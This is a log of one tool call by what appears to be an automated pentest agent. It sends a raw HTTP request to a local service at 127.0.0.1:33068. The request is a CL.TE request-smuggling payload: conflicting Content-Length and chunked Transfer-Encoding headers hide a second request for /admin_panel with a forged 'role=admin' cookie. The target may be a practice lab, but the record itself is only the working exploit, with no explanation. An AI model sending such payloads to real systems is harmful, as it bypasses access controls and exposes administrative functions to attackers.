# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"CL.TE 前缀投毒: 后端按 TE 将内嵌的 GET /admin_panel 当作下一请求, 观察是否返回管理员内容","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"max-body-size":2048,"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n5e\r\nGET /admin_panel HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nCookie: role=admin; session=Yd4lbemEGKIMmhbpVQ-4p-PHD-ujtLa5ui1DDc_WmBw\r\n\r\n0\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"identifier":"clte_inband_admin"}
```

